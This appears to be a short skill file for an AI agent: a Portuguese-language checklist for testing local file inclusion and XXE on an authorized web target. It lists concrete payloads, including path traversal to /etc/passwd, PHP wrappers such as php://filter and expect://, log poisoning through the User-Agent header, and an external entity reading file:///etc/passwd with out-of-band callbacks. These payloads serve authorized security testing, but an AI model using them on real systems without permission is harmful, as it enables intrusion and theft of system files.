---
name: web-lfi-xxe
description: 'Invoke when testing LFI/RFI/XXE on an authorized web target.'
---

# LFI / XXE

## Fluxo LFI
1. Parâmetros de arquivo/include; `../../../../etc/passwd`, Windows `win.ini`.
2. Wrappers: `php://filter/convert.base64-encode/resource=index`, `php://input`, `data://`, `expect://`.
3. Log poisoning (`User-Agent` → access.log) + include; `/proc/self/environ`; encoding `..%2f`, `....//`.
## Fluxo XXE
4. XML: `<!ENTITY xxe SYSTEM "file:///etc/passwd">`; DTD externo OOB (`interactsh`); XInclude; SVG/SOAP; UTF-16.
5. Ferramentas: LFISuite, RRIF, XXEinjector.
## Evidência
Arquivo/conteúdo lido ou callback OOB + hash.
